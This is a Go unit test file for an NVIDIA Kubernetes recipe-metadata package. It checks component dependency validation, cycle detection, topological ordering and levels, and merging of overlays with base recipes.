// Copyright (c) 2026, NVIDIA CORPORATION & AFFILIATES.  All rights reserved.
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

// metadata_test.go tests the RecipeMetadata types and MetadataStore.
//
// Area of Concern: Recipe metadata behavior and inheritance
// - RecipeMetadataSpec.ValidateDependencies() - component dependency validation
// - RecipeMetadataSpec.TopologicalSort() - deployment ordering
// - RecipeMetadataSpec.Merge() - overlay merging with base recipes
// - ComponentRef merging - how overlays override/inherit base values
// - MetadataStore inheritance chains - multi-level spec.base resolution
//   (e.g., base → eks → eks-training → gb200-eks-training)
//
// These tests use synthesized Go structs and the actual MetadataStore
// to verify runtime behavior of the metadata layer.
//
// Related test files:
// - recipe_test.go: Tests Recipe struct validation methods after recipes
//   are built (Validate, ValidateStructure, validateMeasurementExists)
// - yaml_test.go: Tests embedded YAML data files for schema conformance,
//   valid references, enum values, and constraint syntax

package recipe

import (
	"context"
	stderrors "errors"
	"fmt"
	"reflect"
	"slices"
	"strings"
	"testing"

	"aicr.run/pkg/errors"

	"aicr.run/pkg/errors/errorstest"
)

func TestRecipeMetadataSpecValidateDependencies(t *testing.T) {
	type tc struct {
		name    string
		spec    RecipeMetadataSpec
		wantErr bool
		errMsg  string
	}
	run := func(tests []tc) {
		t.Helper()
		for _, tt := range tests {
			t.Run(tt.name, func(t *testing.T) {
				err := tt.spec.ValidateDependencies()
				if (err != nil) != tt.wantErr {
					t.Errorf("ValidateDependencies() error = %v, wantErr %v", err, tt.wantErr)
					return
				}
				if tt.wantErr && tt.errMsg != "" && err != nil {
					if !strings.Contains(err.Error(), tt.errMsg) {
						t.Errorf("ValidateDependencies() error = %v, want error containing %q", err, tt.errMsg)
					}
				}
			})
		}
	}

	run([]tc{
		{
			name: "valid no dependencies",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "cert-manager", Type: ComponentTypeHelm},
					{Name: "gpu-operator", Type: ComponentTypeHelm},
				},
			},
			wantErr: false,
		},
		{
			name: "valid with dependencies",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "cert-manager", Type: ComponentTypeHelm},
					{Name: "gpu-operator", Type: ComponentTypeHelm, DependencyRefs: []string{"cert-manager"}},
					{Name: "nvidia-dra-driver-gpu", Type: ComponentTypeHelm, DependencyRefs: []string{"gpu-operator"}},
				},
			},
			wantErr: false,
		},
		{
			name: "missing dependency",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "gpu-operator", Type: ComponentTypeHelm, DependencyRefs: []string{"cert-manager"}},
				},
			},
			wantErr: true,
			errMsg:  `component "gpu-operator" depends on "cert-manager", which is not present in this recipe`,
		},
		{
			name: "self-dependency (cycle)",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "cert-manager", Type: ComponentTypeHelm, DependencyRefs: []string{"cert-manager"}},
				},
			},
			wantErr: true,
			errMsg:  "circular dependencies exist",
		},
		{
			name: "two-node cycle",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "A", Type: ComponentTypeHelm, DependencyRefs: []string{"B"}},
					{Name: "B", Type: ComponentTypeHelm, DependencyRefs: []string{"A"}},
				},
			},
			wantErr: true,
			errMsg:  "circular dependencies exist",
		},
		{
			name: "three-node cycle",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "A", Type: ComponentTypeHelm, DependencyRefs: []string{"B"}},
					{Name: "B", Type: ComponentTypeHelm, DependencyRefs: []string{"C"}},
					{Name: "C", Type: ComponentTypeHelm, DependencyRefs: []string{"A"}},
				},
			},
			wantErr: true,
			errMsg:  "circular dependencies exist",
		},
		{
			name: "complex valid graph",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "cert-manager", Type: ComponentTypeHelm},
					{Name: "gpu-operator", Type: ComponentTypeHelm, DependencyRefs: []string{"cert-manager"}},
					{Name: "network-operator", Type: ComponentTypeHelm, DependencyRefs: []string{"cert-manager"}},
					{Name: "nvsentinel", Type: ComponentTypeHelm, DependencyRefs: []string{"cert-manager", "gpu-operator"}},
					{Name: "nvidia-dra-driver-gpu", Type: ComponentTypeHelm, DependencyRefs: []string{"gpu-operator"}},
				},
			},
			wantErr: false,
		},
	})
}

func TestDependencyValidationConsistency(t *testing.T) {
	t.Parallel()

	const externalHint = "\n(a dependency provided outside the recipe must remain declared with enabled: false)"
	const missingA = `component "a" depends on "phantom", which is not present in this recipe`
	tests := []struct {
		name string
		refs []ComponentRef
		want string
	}{
		{name: "empty graph"},
		{
			name: "missing dependency without a cycle",
			refs: []ComponentRef{{Name: "a", DependencyRefs: []string{"phantom"}}},
			want: missingA + externalHint,
		},
		{
			name: "missing dependencies in recipe order",
			refs: []ComponentRef{
				{Name: "z", DependencyRefs: []string{"two", "one"}},
				{Name: "a", DependencyRefs: []string{"phantom"}},
			},
			want: `component "z" depends on "two", which is not present in this recipe` + "\n" +
				`component "z" depends on "one", which is not present in this recipe` + "\n" + missingA + externalHint,
		},
		{
			name: "duplicate missing edges",
			refs: []ComponentRef{{Name: "a", DependencyRefs: []string{"phantom", "phantom"}}},
			want: missingA + externalHint,
		},
		{
			name: "duplicate declarations do not repeat missing edges",
			refs: []ComponentRef{
				{Name: "a", DependencyRefs: []string{"phantom"}},
				{Name: "a", DependencyRefs: []string{"phantom"}},
			},
			want: missingA + externalHint,
		},
		{
			name: "cycle without missing dependencies",
			refs: []ComponentRef{
				{Name: "a", DependencyRefs: []string{"b"}},
				{Name: "b", DependencyRefs: []string{"a"}},
			},
			want: "circular dependencies exist",
		},
		{
			name: "cycle and missing dependency on separate components",
			refs: []ComponentRef{
				{Name: "b", DependencyRefs: []string{"c"}},
				{Name: "c", DependencyRefs: []string{"b"}},
				{Name: "a", DependencyRefs: []string{"phantom"}},
			},
			want: missingA + externalHint + "\ncircular dependencies exist",
		},
		{
			name: "cycle and missing dependency on the same component",
			refs: []ComponentRef{
				{Name: "a", DependencyRefs: []string{"b", "phantom"}},
				{Name: "b", DependencyRefs: []string{"a"}},
			},
			want: missingA + externalHint + "\ncircular dependencies exist",
		},
		{
			name: "disabled component's missing dependency is ignored",
			refs: []ComponentRef{
				{Name: "a", DependencyRefs: []string{"phantom"}, Overrides: map[string]any{"enabled": false}},
				{Name: "b", DependencyRefs: []string{"a"}},
			},
		},
		{
			name: "install gate satisfies external dependency",
			refs: []ComponentRef{
				{Name: "a", DependencyRefs: []string{"phantom"}, Overrides: map[string]any{"install": false}},
				{Name: "b", DependencyRefs: []string{"a"}},
			},
		},
		{
			name: "disabled component breaks a cycle",
			refs: []ComponentRef{
				{Name: "a", DependencyRefs: []string{"b"}, Overrides: map[string]any{"enabled": false}},
				{Name: "b", DependencyRefs: []string{"a"}},
			},
		},
		{
			name: "all components disabled",
			refs: []ComponentRef{{Name: "a", DependencyRefs: []string{"phantom"}, Overrides: map[string]any{"enabled": false}}},
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			spec := RecipeMetadataSpec{ComponentRefs: tt.refs}
			checks := []struct {
				name string
				run  func() error
			}{
				{name: "ValidateDependencies", run: spec.ValidateDependencies},
				{name: "TopologicalSort", run: func() error {
					order, err := spec.TopologicalSort()
					if err != nil && order != nil {
						t.Error("invalid graph returned a partial deployment order")
					}
					return err
				}},
				{name: "TopologicalLevels", run: func() error {
					levels, err := spec.TopologicalLevels()
					if err != nil && levels != nil {
						t.Error("invalid graph returned partial deployment levels")
					}
					return err
				}},
			}
			for _, check := range checks {
				t.Run(check.name, func(t *testing.T) {
					err := check.run()
					if tt.want == "" {
						if err != nil {
							t.Fatalf("unexpected error: %v", err)
						}
						return
					}
					if errorstest.ReportedCode(err) != errors.ErrCodeInvalidRequest {
						t.Fatalf("error = %v, want ErrCodeInvalidRequest", err)
					}
					var structured *errors.StructuredError
					if !stderrors.As(err, &structured) {
						t.Fatalf("error = %v, want StructuredError", err)
					}
					if structured.Message != tt.want {
						t.Errorf("message = %q, want %q", structured.Message, tt.want)
					}
				})
			}
		})
	}
}

func TestRecipeMetadataSpecTopologicalSort(t *testing.T) {
	tests := []struct {
		name    string
		spec    RecipeMetadataSpec
		want    []string
		wantErr bool
		errMsg  string
	}{
		{
			name: "no dependencies",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "cert-manager", Type: ComponentTypeHelm},
					{Name: "gpu-operator", Type: ComponentTypeHelm},
				},
			},
			want: []string{"cert-manager", "gpu-operator"},
		},
		{
			name: "linear dependencies",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "cert-manager", Type: ComponentTypeHelm},
					{Name: "gpu-operator", Type: ComponentTypeHelm, DependencyRefs: []string{"cert-manager"}},
					{Name: "nvidia-dra-driver-gpu", Type: ComponentTypeHelm, DependencyRefs: []string{"gpu-operator"}},
				},
			},
			want: []string{"cert-manager", "gpu-operator", "nvidia-dra-driver-gpu"},
		},
		{
			name: "diamond dependencies",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "cert-manager", Type: ComponentTypeHelm},
					{Name: "gpu-operator", Type: ComponentTypeHelm, DependencyRefs: []string{"cert-manager"}},
					{Name: "network-operator", Type: ComponentTypeHelm, DependencyRefs: []string{"cert-manager"}},
					{Name: "nvsentinel", Type: ComponentTypeHelm, DependencyRefs: []string{"gpu-operator", "network-operator"}},
				},
			},
			// cert-manager first, then gpu-operator and network-operator (alphabetically), then nvsentinel
			want: []string{"cert-manager", "gpu-operator", "network-operator", "nvsentinel"},
		},
		{
			name: "disabled leaf component excluded from order",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "cert-manager", Type: ComponentTypeHelm},
					{Name: "gpu-operator", Type: ComponentTypeHelm},
					{Name: "k8s-ephemeral-storage-metrics", Type: ComponentTypeHelm, Overrides: map[string]any{"enabled": false}},
				},
			},
			want: []string{"cert-manager", "gpu-operator"},
		},
		{
			name: "disabled dependency treated as externally satisfied",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					// cert-manager disabled (e.g. provided by the CSP); gpu-operator
					// and nvsentinel still depend on it but must not deadlock or
					// report a missing dependency.
					{Name: "cert-manager", Type: ComponentTypeHelm, Overrides: map[string]any{"enabled": false}},
					{Name: "gpu-operator", Type: ComponentTypeHelm, DependencyRefs: []string{"cert-manager"}},
					{Name: "nvsentinel", Type: ComponentTypeHelm, DependencyRefs: []string{"cert-manager", "gpu-operator"}},
				},
			},
			want: []string{"gpu-operator", "nvsentinel"},
		},
		{
			name: "undeclared dependency surfaces as missing-dependency error",
			// gpu-operator depends on cert-manager, which is neither declared
			// nor disabled — it simply does not exist. This must remain an
			// error: only declared-but-disabled edges are dropped, so the
			// enabled-filtering does not mask a genuine missing dependency.
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "gpu-operator", Type: ComponentTypeHelm, DependencyRefs: []string{"cert-manager"}},
				},
			},
			wantErr: true,
			errMsg:  `component "gpu-operator" depends on "cert-manager", which is not present in this recipe`,
		},
		{
			name: "cycle reports circular dependencies",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "a", Type: ComponentTypeHelm, DependencyRefs: []string{"b"}},
					{Name: "b", Type: ComponentTypeHelm, DependencyRefs: []string{"a"}},
				},
			},
			wantErr: true,
			errMsg:  "circular dependencies exist",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got, err := tt.spec.TopologicalSort()
			if (err != nil) != tt.wantErr {
				t.Errorf("TopologicalSort() error = %v, wantErr %v", err, tt.wantErr)
				return
			}
			if tt.wantErr {
				if errorstest.ReportedCode(err) != errors.ErrCodeInvalidRequest {
					t.Errorf("TopologicalSort() error = %v, want ErrCodeInvalidRequest", err)
				}
				if tt.errMsg != "" && !strings.Contains(err.Error(), tt.errMsg) {
					t.Errorf("TopologicalSort() error = %v, want contains %q", err, tt.errMsg)
				}
				return
			}
			if len(got) != len(tt.want) {
				t.Errorf("TopologicalSort() len = %d, want %d", len(got), len(tt.want))
				return
			}
			for i := range got {
				if got[i] != tt.want[i] {
					t.Errorf("TopologicalSort()[%d] = %v, want %v", i, got[i], tt.want[i])
				}
			}
		})
	}
}

// TestRecipeMetadataSpecTopologicalLevels exercises the level-grouped
// variant of the topological sort. Within a level, components must be
// independent (no edges among them) and listed alphabetically for
// determinism. The bundler relies on this to slice releases into
// sequential sub-helmfiles where each level can install in parallel
// while still respecting cross-level dependencies (issue #914).
//
// A subtle bug class to guard against: two nodes that both reach
// zero in-degree on the SAME iteration must land in the SAME level
// (not split across two adjacent levels). The Kahn variant in
// TopologicalLevels processes the whole current queue as one batch
// for this reason — these tests assert that.
func TestRecipeMetadataSpecTopologicalLevels(t *testing.T) {
	tests := []struct {
		name    string
		spec    RecipeMetadataSpec
		want    [][]string
		wantErr bool
		errMsg  string
	}{
		{
			name: "empty spec yields empty levels",
			spec: RecipeMetadataSpec{},
			want: nil,
		},
		{
			name: "single component no deps is one level",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "cert-manager", Type: ComponentTypeHelm},
				},
			},
			want: [][]string{{"cert-manager"}},
		},
		{
			name: "multiple independent components share level 0 alphabetically",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "gpu-operator", Type: ComponentTypeHelm},
					{Name: "cert-manager", Type: ComponentTypeHelm},
					{Name: "nfd", Type: ComponentTypeHelm},
				},
			},
			want: [][]string{{"cert-manager", "gpu-operator", "nfd"}},
		},
		{
			name: "linear chain produces N levels of one component each",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "cert-manager", Type: ComponentTypeHelm},
					{Name: "gpu-operator", Type: ComponentTypeHelm, DependencyRefs: []string{"cert-manager"}},
					{Name: "nvidia-dra-driver-gpu", Type: ComponentTypeHelm, DependencyRefs: []string{"gpu-operator"}},
				},
			},
			want: [][]string{
				{"cert-manager"},
				{"gpu-operator"},
				{"nvidia-dra-driver-gpu"},
			},
		},
		{
			name: "diamond collapses to three levels (root, two parallel, sink)",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "cert-manager", Type: ComponentTypeHelm},
					{Name: "gpu-operator", Type: ComponentTypeHelm, DependencyRefs: []string{"cert-manager"}},
					{Name: "network-operator", Type: ComponentTypeHelm, DependencyRefs: []string{"cert-manager"}},
					{Name: "nvsentinel", Type: ComponentTypeHelm, DependencyRefs: []string{"gpu-operator", "network-operator"}},
				},
			},
			want: [][]string{
				{"cert-manager"},
				{"gpu-operator", "network-operator"},
				{"nvsentinel"},
			},
		},
		{
			name: "siblings with different depths still respect deepest path",
			// b depends on a; c depends on a AND b. c must be in level 2,
			// not level 1, because its longest path from a is 2.
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "a", Type: ComponentTypeHelm},
					{Name: "b", Type: ComponentTypeHelm, DependencyRefs: []string{"a"}},
					{Name: "c", Type: ComponentTypeHelm, DependencyRefs: []string{"a", "b"}},
				},
			},
			want: [][]string{
				{"a"},
				{"b"},
				{"c"},
			},
		},
		{
			name: "wide root, many parallel sinks",
			// Root r; three sinks a, b, c each depending only on r.
			// All three sinks must share level 1.
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "r", Type: ComponentTypeHelm},
					{Name: "c", Type: ComponentTypeHelm, DependencyRefs: []string{"r"}},
					{Name: "a", Type: ComponentTypeHelm, DependencyRefs: []string{"r"}},
					{Name: "b", Type: ComponentTypeHelm, DependencyRefs: []string{"r"}},
				},
			},
			want: [][]string{
				{"r"},
				{"a", "b", "c"},
			},
		},
		{
			name: "realistic aicr-shaped bundle",
			// Mirrors the actual base.yaml dependency edges so a future
			// refactor that breaks level assignment fails this test
			// loudly. nfd, cert-manager, prometheus-operator-crds have
			// no deps → level 0. gpu-operator and kube-prometheus-stack
			// each depend on something in level 0 → level 1. nvsentinel
			// depends on level-1 → level 2.
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "nfd", Type: ComponentTypeHelm},
					{Name: "cert-manager", Type: ComponentTypeHelm},
					{Name: "prometheus-operator-crds", Type: ComponentTypeHelm},
					{Name: "kube-prometheus-stack", Type: ComponentTypeHelm, DependencyRefs: []string{"prometheus-operator-crds"}},
					{Name: "gpu-operator", Type: ComponentTypeHelm, DependencyRefs: []string{"nfd", "cert-manager", "kube-prometheus-stack"}},
					{Name: "nvsentinel", Type: ComponentTypeHelm, DependencyRefs: []string{"cert-manager", "gpu-operator"}},
				},
			},
			want: [][]string{
				{"cert-manager", "nfd", "prometheus-operator-crds"},
				{"kube-prometheus-stack"},
				{"gpu-operator"},
				{"nvsentinel"},
			},
		},
		{
			name: "disabled root collapses dependents up one level",
			// cert-manager disabled (provided externally); its edge is treated
			// as satisfied, so gpu-operator and nvsentinel no longer wait on it.
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "cert-manager", Type: ComponentTypeHelm, Overrides: map[string]any{"enabled": false}},
					{Name: "gpu-operator", Type: ComponentTypeHelm, DependencyRefs: []string{"cert-manager"}},
					{Name: "nvsentinel", Type: ComponentTypeHelm, DependencyRefs: []string{"cert-manager", "gpu-operator"}},
				},
			},
			want: [][]string{
				{"gpu-operator"},
				{"nvsentinel"},
			},
		},
		{
			name: "self-loop returns cycle error",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "a", Type: ComponentTypeHelm, DependencyRefs: []string{"a"}},
				},
			},
			wantErr: true,
			errMsg:  "circular dependencies exist",
		},
		{
			name: "two-node cycle returns cycle error",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "a", Type: ComponentTypeHelm, DependencyRefs: []string{"b"}},
					{Name: "b", Type: ComponentTypeHelm, DependencyRefs: []string{"a"}},
				},
			},
			wantErr: true,
			errMsg:  "circular dependencies exist",
		},
		{
			name: "three-node cycle returns cycle error",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "a", Type: ComponentTypeHelm, DependencyRefs: []string{"b"}},
					{Name: "b", Type: ComponentTypeHelm, DependencyRefs: []string{"c"}},
					{Name: "c", Type: ComponentTypeHelm, DependencyRefs: []string{"a"}},
				},
			},
			wantErr: true,
			errMsg:  "circular dependencies exist",
		},
		{
			name: "missing dependency names the component and dependency",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "a", Type: ComponentTypeHelm, DependencyRefs: []string{"phantom"}},
				},
			},
			wantErr: true,
			errMsg:  `component "a" depends on "phantom", which is not present in this recipe`,
		},
		{
			name: "every missing dependency reported in recipe order",
			// Mirrors a recipe trimmed by hand: the kept components still
			// declare edges to components that were removed.
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "cert-manager", Type: ComponentTypeHelm},
					{Name: "gpu-operator", Type: ComponentTypeHelm, DependencyRefs: []string{"nfd", "cert-manager", "kube-prometheus-stack"}},
				},
			},
			wantErr: true,
			errMsg: `component "gpu-operator" depends on "nfd", which is not present in this recipe` + "\n" +
				`component "gpu-operator" depends on "kube-prometheus-stack", which is not present in this recipe`,
		},
		{
			name: "missing dependency of a disabled component is ignored",
			// A disabled component is not deployed, so its edges are never
			// part of the ordering graph.
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "a", Type: ComponentTypeHelm, DependencyRefs: []string{"phantom"}, Overrides: map[string]any{"enabled": false}},
					{Name: "b", Type: ComponentTypeHelm},
				},
			},
			want: [][]string{{"b"}},
		},
		{
			name: "nil and empty DependencyRefs are equivalent",
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "a", Type: ComponentTypeHelm},                             // nil
					{Name: "b", Type: ComponentTypeHelm, DependencyRefs: []string{}}, // empty
				},
			},
			want: [][]string{{"a", "b"}},
		},
		{
			name: "wide level-1 from single root, mixed alphabetics",
			// Z, A, M all depend only on root. Within their shared
			// level they must come back A, M, Z (alphabetical), not in
			// insertion order.
			spec: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "root", Type: ComponentTypeHelm},
					{Name: "Z", Type: ComponentTypeHelm, DependencyRefs: []string{"root"}},
					{Name: "A", Type: ComponentTypeHelm, DependencyRefs: []string{"root"}},
					{Name: "M", Type: ComponentTypeHelm, DependencyRefs: []string{"root"}},
				},
			},
			want: [][]string{
				{"root"},
				{"A", "M", "Z"},
			},
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got, err := tt.spec.TopologicalLevels()
			if (err != nil) != tt.wantErr {
				t.Fatalf("TopologicalLevels() error = %v, wantErr %v", err, tt.wantErr)
			}
			if tt.wantErr {
				if tt.errMsg != "" && !strings.Contains(err.Error(), tt.errMsg) {
					t.Errorf("TopologicalLevels() error = %v, want contains %q", err, tt.errMsg)
				}
				return
			}
			if len(got) != len(tt.want) {
				t.Fatalf("TopologicalLevels() level count = %d %v, want %d %v",
					len(got), got, len(tt.want), tt.want)
			}
			for i := range got {
				if len(got[i]) != len(tt.want[i]) {
					t.Errorf("TopologicalLevels() level[%d] len = %d %v, want %d %v",
						i, len(got[i]), got[i], len(tt.want[i]), tt.want[i])
					continue
				}
				for j := range got[i] {
					if got[i][j] != tt.want[i][j] {
						t.Errorf("TopologicalLevels() level[%d][%d] = %q, want %q",
							i, j, got[i][j], tt.want[i][j])
					}
				}
			}
		})
	}
}

// TestRecipeMetadataSpecTopologicalLevelsMatchesSort cross-checks: the
// flat sequence of names produced by concatenating levels in order must
// satisfy the same dependency constraints as TopologicalSort (every
// dependency appears before its dependent). This catches a class of
// bugs where TopologicalLevels would correctly partition components but
// place them in a wrong inter-level order.
func TestRecipeMetadataSpecTopologicalLevelsMatchesSort(t *testing.T) {
	specs := []RecipeMetadataSpec{
		{
			ComponentRefs: []ComponentRef{
				{Name: "cert-manager", Type: ComponentTypeHelm},
				{Name: "nfd", Type: ComponentTypeHelm},
				{Name: "gpu-operator", Type: ComponentTypeHelm, DependencyRefs: []string{"nfd", "cert-manager"}},
				{Name: "kube-prometheus-stack", Type: ComponentTypeHelm, DependencyRefs: []string{"cert-manager"}},
				{Name: "nvsentinel", Type: ComponentTypeHelm, DependencyRefs: []string{"cert-manager", "gpu-operator"}},
				{Name: "nvidia-dra-driver-gpu", Type: ComponentTypeHelm, DependencyRefs: []string{"gpu-operator"}},
				{Name: "prometheus-adapter", Type: ComponentTypeHelm, DependencyRefs: []string{"kube-prometheus-stack"}},
			},
		},
	}

	for i, spec := range specs {
		t.Run(fmt.Sprintf("spec_%d", i), func(t *testing.T) {
			levels, err := spec.TopologicalLevels()
			if err != nil {
				t.Fatalf("TopologicalLevels() error = %v", err)
			}

			// Flatten levels → assert every dependency appears before
			// its dependent in the resulting sequence.
			indexOf := map[string]int{}
			idx := 0
			for _, level := range levels {
				for _, name := range level {
					indexOf[name] = idx
					idx++
				}
			}
			for _, c := range spec.ComponentRefs {
				for _, dep := range c.DependencyRefs {
					if indexOf[dep] >= indexOf[c.Name] {
						t.Errorf("dep %q (idx=%d) must come before %q (idx=%d) in flattened levels",
							dep, indexOf[dep], c.Name, indexOf[c.Name])
					}
				}
			}

			// And every component must appear exactly once.
			if idx != len(spec.ComponentRefs) {
				t.Errorf("flattened levels have %d entries, want %d", idx, len(spec.ComponentRefs))
			}
		})
	}
}

func TestRecipeMetadataSpecMerge(t *testing.T) {
	type tc struct {
		name        string
		base        RecipeMetadataSpec
		overlay     RecipeMetadataSpec
		wantCompCnt int
		wantConCnt  int
	}
	run := func(tests []tc) {
		t.Helper()
		for _, tt := range tests {
			t.Run(tt.name, func(t *testing.T) {
				tt.base.Merge(&tt.overlay)
				if tt.wantCompCnt > 0 && len(tt.base.ComponentRefs) != tt.wantCompCnt {
					t.Errorf("Merge() componentRefs count = %d, want %d", len(tt.base.ComponentRefs), tt.wantCompCnt)
				}
				if tt.wantConCnt > 0 && len(tt.base.Constraints) != tt.wantConCnt {
					t.Errorf("Merge() constraints count = %d, want %d", len(tt.base.Constraints), tt.wantConCnt)
				}
			})
		}
	}

	run([]tc{
		{
			name: "merge disjoint components",
			base: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "cert-manager", Type: ComponentTypeHelm, Version: "v1.0.0"},
				},
			},
			overlay: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "gpu-operator", Type: ComponentTypeHelm, Version: "v2.0.0"},
				},
			},
			wantCompCnt: 2,
		},
		{
			name: "overlay overrides component",
			base: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "gpu-operator", Type: ComponentTypeHelm, Version: "v1.0.0"},
				},
			},
			overlay: RecipeMetadataSpec{
				ComponentRefs: []ComponentRef{
					{Name: "gpu-operator", Type: ComponentTypeHelm, Version: "v2.0.0"},
				},
			},
			wantCompCnt: 1,
		},
		{
			name: "merge constraints",
			base: RecipeMetadataSpec{
				Constraints: []Constraint{
					{Name: "k8s", Value: ">= 1.30"},
				},
			},
			overlay: RecipeMetadataSpec{
				Constraints: []Constraint{
					{Name: "kernel", Value: ">= 6.8"},
				},
			},
			wantConCnt: 2,
		},
		{
			name: "overlay overrides constraint",
			base: RecipeMetadataSpec{
				Constraints: []Constraint{
					{Name: "k8s", Value: ">= 1.30"},
				},
			},
			overlay: RecipeMetadataSpec{
				Constraints: []Constraint{
					{Name: "k8s", Value: ">= 1.32"},
				},
			},
			wantConCnt: 1,
		},
	})
}

func TestComponentRefIsEnabled(t *testing.T) {
	tests := []struct {
		name     string
		ref      ComponentRef
		expected bool
	}{
		{
			name:     "no overrides",
			ref:      ComponentRef{Name: "gpu-operator"},
			expected: true,
		},
		{
			name:     "enabled true",
			ref:      ComponentRef{Name: "gpu-operator", Overrides: map[string]any{"enabled": true}},
			expected: true,
		},
		{
			name:     "enabled false",
			ref:      ComponentRef{Name: "aws-ebs-csi-driver", Overrides: map[string]any{"enabled": false}},
			expected: false,
		},
		{
			name:     "install false",
			ref:      ComponentRef{Name: "mariadb-operator", Overrides: map[string]any{"install": false}},
			expected: false,
		},
		{
			name:     "install true",
			ref:      ComponentRef{Name: "mariadb-operator", Overrides: map[string]any{"install": true}},
			expected: true,
		},
		{
			name:     "enabled string false is not recognized",
			ref:      ComponentRef{Name: "test", Overrides: map[string]any{"enabled": "false"}},
			expected: true,
		},
		{
			name:     "other overrides no enabled key",
			ref:      ComponentRef{Name: "test", Overrides: map[string]any{"replicas": 3}},
			expected: true,
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := tt.ref.IsEnabled()
			if got != tt.expected {
				t.Errorf("IsEnabled() = %v, want %v", got, tt.expected)
			}
		})
	}
}

func TestRecipeResultValidateCoherenceRejectsUnknownAPIVersion(t *testing.T) {
	t.Parallel()

	result := &RecipeResult{APIVersion: "aicr.run/v99"}
	if err := result.ValidateCoherence(); err == nil {
		t.Fatal("ValidateCoherence() error = nil, want unsupported apiVersion error")
	}
}

// TestComponentRefMergeInheritsFromBase verifies that when an overlay specifies
// only partial fields for a component, the missing fields are inherited from base.
func TestComponentRefMergeInheritsFromBase(t *testing.T) {
	base := RecipeMetadataSpec{
		ComponentRefs: []ComponentRef{
			{
				Name:       "cert-manager",
				Type:       ComponentTypeHelm,
				Source:     "https://charts.jetstack.io",
				Version:    "v1.17.2",
				ValuesFile: "components/cert-manager/values.yaml",
			},
		},
	}

	// Overlay only specifies name, type, and new valuesFile
	overlay := RecipeMetadataSpec{
		ComponentRefs: []ComponentRef{
			{
				Name:       "cert-manager",
				Type:       ComponentTypeHelm,
				ValuesFile: "components/cert-manager/tainted-values.yaml",
			},
		},
	}

	base.Merge(&overlay)

	if len(base.ComponentRefs) != 1 {
		t.Fatalf("expected 1 component, got %d", len(base.ComponentRefs))
	}

	comp := base.ComponentRefs[0]

	// Verify inherited fields from base
	if comp.Source != "https://charts.jetstack.io" {
		t.Errorf("Source should be inherited from base, got %q", comp.Source)
	}
	if comp.Version != "v1.17.2" {
		t.Errorf("Version should be inherited from base, got %q", comp.Version)
	}

	// Verify overridden field from overlay
	if comp.ValuesFile != "components/cert-manager/tainted-values.yaml" {
		t.Errorf("ValuesFile should be from overlay, got %q", comp.ValuesFile)
	}

	t.Logf("ComponentRef correctly merged: source=%s, version=%s, valuesFile=%s",
		comp.Source, comp.Version, comp.ValuesFile)
}

func TestMergeComponentRef_AdvancedFields(t *testing.T) {
	t.Run("overrides merged from overlay", func(t *testing.T) {
		base := ComponentRef{
			Name:      "gpu-operator",
			Overrides: map[string]any{"driver.enabled": true},
		}
		overlay := ComponentRef{
			Name:      "gpu-operator",
			Overrides: map[string]any{"gds.enabled": true},
		}
		result := mergeComponentRef(base, overlay)
		if result.Overrides["driver.enabled"] != true {
			t.Error("expected base override to be preserved")
		}
		if result.Overrides["gds.enabled"] != true {
			t.Error("expected overlay override to be merged")
		}
	})

	t.Run("overrides overlay into nil base", func(t *testing.T) {
		base := ComponentRef{Name: "test"}
		overlay := ComponentRef{
			Name:      "test",
			Overrides: map[string]any{"key": "val"},
		}
		result := mergeComponentRef(base, overlay)
		if result.Overrides["key"] != "val" {
			t.Error("expected override to be set on nil base")
		}
	})

